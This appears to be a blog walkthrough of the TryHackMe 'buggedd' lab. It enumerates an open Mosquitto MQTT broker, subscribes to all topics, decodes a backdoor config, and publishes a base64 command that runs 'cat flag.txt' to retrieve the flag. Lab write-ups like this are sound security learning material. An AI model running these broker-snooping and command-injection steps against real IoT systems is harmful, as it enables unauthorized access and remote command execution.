---
title: "TryHackMe buggedd Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-09-07 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,buggedd,Walkthrough,Linux]
image :
    path : /assets/img/buggedd/banner.png
---

- buggedd is an IoT flavoured room on TryHackMe that is all about MQTT . the only thing listening is a Mosquitto broker , and by subscribing to every topic we discover a hidden smart home backdoor that accepts base64 encoded commands , which we use to read the flag .

| Name       | buggedd   |
| ---------- | --------- |
| Level      | Easy      |
| Technology | Linux     |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- nmap found a single open port , a Mosquitto MQTT broker on 1883 .

```bash
nmap -sV -p- 10.10.77.193 --min-rate=1000
```

```
1883/tcp open  mosquitto version 2.0.14
```

- MQTT is a publish / subscribe protocol , so the first move is to subscribe to the wildcard topic `#` and watch everything flowing through the broker .

```bash
mosquitto_sub -h 10.10.77.193 -p 1883 -t '#' -v
```

- among the normal smart home chatter ( thermostat , lights , toaster , speaker ) there was an odd `config` topic publishing a base64 blob .

```
yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config eyJpZCI6ImNkZDFiMWMw...
```

## <span style="color: DarkSalmon;"><b># Exploitation</b></span>
---------
- decoding that base64 config revealed a hidden backdoor definition : an `id` , a list of registered commands ( `HELP` , `CMD` , `SYS` ) , and the publish / subscribe topics it listens on .

```json
{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","registered_commands":["HELP","CMD","SYS"],"pub_topic":"U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub","sub_topic":"XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub"}
```

- so the backdoor listens on the `sub` topic and answers on the `pub` topic . publishing a `HELP` command to it showed the expected message format : a base64 encoded JSON with `id` , `cmd` and `arg` .

```
Format: base64({"id": "<backdoor id>", "cmd": "<command>", "arg": "<argument>"})
```

- that is effectively remote command execution . i built the command to read the flag , base64 encoded it , and published it to the backdoor's sub topic while keeping my subscription open to catch the response .

```json
{"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "cat flag.txt"}
```

```bash
mosquitto_pub -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "<base64 of the above>" -h 10.10.77.193 -p 1883
```

- the backdoor ran my command and published the base64 encoded result back on its pub topic , which decoded straight to the flag .

```
U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub  <base64>  ->  flag{<redacted>}
```

- buggedd is a lovely little introduction to MQTT security , just subscribe to everything , spot the odd topic out , and realise an exposed command backdoor is sitting on the broker in plain sight .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
